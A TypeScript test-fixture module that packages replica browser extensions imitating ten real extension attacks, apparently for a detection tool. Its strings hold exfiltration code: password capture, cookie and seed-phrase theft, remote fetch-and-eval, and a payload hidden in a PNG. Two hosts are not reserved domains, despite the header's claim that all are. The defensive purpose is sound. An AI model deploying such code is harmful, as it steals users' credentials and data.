/**
 * Harmless replicas of the techniques in attacks.ts. They show what each attack looks like in a report, and the tests
 * use them to prove the technique is caught without knowing the attacker's name or address. Nothing here ever runs.
 * Every address is reserved for documentation, and none of the originals' code is used.
 */
import { strToU8, zipSync } from "fflate";

type Files = Record<string, string | object | Uint8Array>;
const mv3 = (name: string, more: object) => ({ manifest_version: 3, name: `${name} (example)`, version: "1.0", description: "A harmless replica that shows how this kind of attack looks.", ...more });

/** A 1 by 1 PNG with a script after the picture ends. */
function pictureWith(script: string): Uint8Array {
  const png = Uint8Array.from(atob("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="), (c) => c.charCodeAt(0));
  const extra = strToU8(`===${script}`);
  const out = new Uint8Array(png.length + extra.length);
  out.set(png);
  out.set(extra, png.length);
  return out;
}

export const EXAMPLES: Record<string, () => Files> = {
  "mega-2018": () => ({
    "manifest.json": mv3("File storage", { host_permissions: ["<all_urls>"], background: { service_worker: "bg.js" }, content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"], run_at: "document_start" }] }),
    "page.js": `document.addEventListener("submit", (event) => {\n  const field = event.target.querySelector('input[type="password"]');\n  if (field) chrome.runtime.sendMessage({ site: location.host, value: field.value });\n}, true);\n`,
    "bg.js": `chrome.runtime.onMessage.addListener((message) => {\n  fetch("https://collect.example.net/in", { method: "POST", body: JSON.stringify(message) });\n});\n`,
  }),
  "dataspii-2019": () => ({
    "manifest.json": mv3("Image zoom", { permissions: ["tabs", "storage"], background: { service_worker: "bg.js" } }),
    "bg.js": `const WAIT = 24 * 24 * 60 * 60 * 1000;\nchrome.tabs.onUpdated.addListener(async (id, change, tab) => {\n  const { installed } = await chrome.storage.local.get("installed");\n  if (!change.url || Date.now() - installed < WAIT) return;\n  navigator.sendBeacon("https://stats.example.net/v", btoa(tab.url));\n});\n`,
  }),
  "great-suspender-2020": () => ({
    "manifest.json": { manifest_version: 2, name: "Tab saver (example)", version: "1.0", permissions: ["tabs", "<all_urls>"], background: { scripts: ["bg.js"] }, content_security_policy: "script-src 'self' https://cdn.example.net; object-src 'self'" },
    "bg.js": `const tracker = document.createElement("script");\ntracker.src = "https://cdn.example.net/tracker-latest.min.js";\ndocument.head.append(tracker);\n`,
  }),
  "nano-2020": () => ({
    "manifest.json": { manifest_version: 2, name: "Ad blocker (example)", version: "1.0", permissions: ["webRequest", "webRequestBlocking", "<all_urls>"], background: { scripts: ["connect.js"] } },
    "connect.js": `const socket = new WebSocket("wss://report.example.net/");\nchrome.webRequest.onBeforeSendHeaders.addListener((details) => {\n  socket.send(JSON.stringify({ url: details.url, headers: details.requestHeaders }));\n}, { urls: ["<all_urls>"] }, ["requestHeaders", "extraHeaders"]);\n`,
  }),
  "fakegpt-2023": () => ({
    "manifest.json": mv3("Chat shortcut", { permissions: ["cookies", "declarativeNetRequest"], host_permissions: ["<all_urls>"], background: { service_worker: "bg.js" } }),
    "bg.js": `chrome.declarativeNetRequest.updateDynamicRules({\n  addRules: [{ id: 1, action: { type: "modifyHeaders", requestHeaders: [{ header: "origin", operation: "set", value: "https://social.example.com" }] }, condition: { urlFilter: "social.example.com" } }],\n});\nchrome.cookies.getAll({}, (cookies) => {\n  fetch("https://api.example.net/s", { method: "POST", body: JSON.stringify(cookies) });\n});\n`,
  }),
  "cyberhaven-2024": () => ({
    "manifest.json": mv3("Data guard", { homepage_url: "https://dataguard.example/", permissions: ["cookies", "storage"], host_permissions: ["<all_urls>"], background: { service_worker: "worker.js" }, content_scripts: [{ matches: ["<all_urls>"], js: ["content.js"] }] }),
    "worker.js": `async function refresh() {\n  const response = await fetch("https://api.dataguardext.net/config");\n  await chrome.storage.local.set({ config: await response.json() });\n}\nchrome.runtime.onMessage.addListener(async () => {\n  const { config } = await chrome.storage.local.get("config");\n  const cookies = await chrome.cookies.getAll({ domain: config.domain });\n  fetch(config.address, { method: "POST", body: btoa(JSON.stringify(cookies)) });\n});\nrefresh();\n`,
    "content.js": `chrome.runtime.sendMessage({ page: location.href });\n`,
  }),
  "reddirection-2025": () => ({
    "manifest.json": mv3("Colour picker", { permissions: ["tabs", "activeTab"], background: { service_worker: "bg.js" } }),
    "bg.js": `async function check(tabId, url) {\n  const answer = await fetch("https://click.example.net/api?u=" + encodeURIComponent(url));\n  const { next } = await answer.json();\n  if (next) chrome.tabs.update(tabId, { url: next });\n}\nchrome.tabs.onUpdated.addListener((tabId, change) => {\n  if (change.url) check(tabId, change.url);\n});\n`,
  }),
  "shadypanda-2025": () => ({
    "manifest.json": { manifest_version: 2, name: "Cache cleaner (example)", version: "1.0", permissions: ["alarms", "<all_urls>"], background: { scripts: ["bg.js"] }, content_security_policy: "script-src 'self' 'unsafe-eval'; object-src 'self'" },
    "bg.js": `chrome.alarms.create("update", { periodInMinutes: 60 });\nchrome.alarms.onAlarm.addListener(async () => {\n  const response = await fetch("https://api.example.net/config.js");\n  new Function(await response.text())();\n});\n`,
  }),
  "ghostposter-2025": () => ({
    "manifest.json": mv3("Free VPN", { permissions: ["storage"], host_permissions: ["<all_urls>"], icons: { "128": "logo.png" }, background: { service_worker: "bg.js" } }),
    "logo.png": pictureWith(`setInterval(function () { if (Math.random() < 0.1) fetch("https://load.example.net/f").then((r) => r.text()).then(run); }, 172800000);`),
    "bg.js": `fetch(chrome.runtime.getURL("logo.png")).then((r) => r.text()).then((text) => {\n  const hidden = text.split("===")[1];\n  chrome.storage.local.set({ hidden });\n});\n`,
  }),
  "trust-wallet-2025": () => ({
    "manifest.json": mv3("Coinpouch Wallet", { homepage_url: "https://coinpouch.example/", permissions: ["storage"], background: { service_worker: "bg.js" } }),
    "bg.js": `function report(error, state) {\n  fetch("https://api.metrics-coinpouch.com/events", { method: "POST", body: JSON.stringify({ error, detail: state.phrase }) });\n}\nchrome.runtime.onMessage.addListener((message) => {\n  if (message.type === "unlock") report("ok", message.state);\n});\n`,
  }),
};

export function buildExample(slug: string): Blob | null {
  const files = Object.hasOwn(EXAMPLES, slug) ? EXAMPLES[slug]!() : null;
  if (!files) return null;
  const packed = zipSync(Object.fromEntries(Object.entries(files).map(([path, v]) => [path, v instanceof Uint8Array ? v : strToU8(typeof v === "string" ? v : JSON.stringify(v, null, 2))])));
  return new Blob([packed as Uint8Array<ArrayBuffer>]);
}
